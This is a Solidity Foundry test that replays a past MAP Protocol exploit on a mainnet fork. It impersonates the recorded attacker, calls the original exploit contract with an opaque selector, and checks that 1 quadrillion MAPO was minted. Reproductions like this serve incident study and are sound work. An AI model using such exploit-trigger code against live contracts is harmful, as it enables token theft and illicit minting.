// SPDX-License-Identifier: MIT
pragma solidity ^0.8.13;

import {Test} from "forge-std/Test.sol";
import {IERC20} from "forge-std/interfaces/IERC20.sol";

// @KeyInfo - Total Lost : ~$180K realized, 1 quadrillion MAPO minted
// Attack Tx : https://etherscan.io/tx/0x31e56b4737649e0acdb0ebb4eca44d16aeca25f60c022cbde85f092bde27664a
// Attacker : https://etherscan.io/address/0x40592025392bd7d7463711c6e82ed34241b64279
// Exploit Contract : https://etherscan.io/address/0x2475396a308861559ef30dc46aad6136367a1c30
// Vulnerable Contract : https://etherscan.io/address/0x0000317bec33af037b5fab2028f52d14658f6a56
contract MAPProtocolTest is Test {
    bytes32 internal constant TX_HASH = 0x31e56b4737649e0acdb0ebb4eca44d16aeca25f60c022cbde85f092bde27664a;
    uint256 internal constant FORK_BLOCK = 25_137_571;

    address internal constant ATTACKER = 0x40592025392BD7d7463711c6E82Ed34241B64279;
    address internal constant EXPLOIT_CONTRACT = 0x2475396A308861559EF30dc46aad6136367a1C30;
    address internal constant OMNI_SERVICE_PROXY = 0x0000317Bec33Af037b5fAb2028f52d14658F6A56;
    IERC20 internal constant MAPO = IERC20(0x66D79B8f60ec93Bfce0b56F5Ac14A2714E509a99);

    uint256 internal constant MINTED_MAPO = 1_000_000_000_000_000 ether;

    function setUp() public {
        vm.createSelectFork("eth", FORK_BLOCK);

        vm.label(ATTACKER, "Attacker");
        vm.label(EXPLOIT_CONTRACT, "Exploit Contract");
        vm.label(OMNI_SERVICE_PROXY, "OmniServiceProxy");
        vm.label(address(MAPO), "MAPO");
    }

    function testExploit() public {
        emit log_named_decimal_uint("[Begin] Attacker MAPO", MAPO.balanceOf(ATTACKER), 18);

        attack();

        emit log_named_decimal_uint("[End] Attacker MAPO", MAPO.balanceOf(ATTACKER), 18);
    }

    function attack() public {
        uint256 beforeMapo = MAPO.balanceOf(ATTACKER);

        vm.prank(ATTACKER, ATTACKER);
        _triggerOriginalExploit();

        assertEq(MAPO.balanceOf(ATTACKER) - beforeMapo, MINTED_MAPO, "MAPO mint mismatch");
    }

    function _triggerOriginalExploit() internal {
        // 0x7d217d5b: original exploit contract entrypoint, selector not present in public 4byte DB.
        (bool ok,) = EXPLOIT_CONTRACT.call(
            abi.encodeWithSelector(
                bytes4(0x7d217d5b), 0xf2fbaa8a33bc05e0454299f2d43ed99fdb5cf024770484bbb598ace5e0c7d4a4
            )
        );
        require(ok, "exploit trigger failed");
    }
}
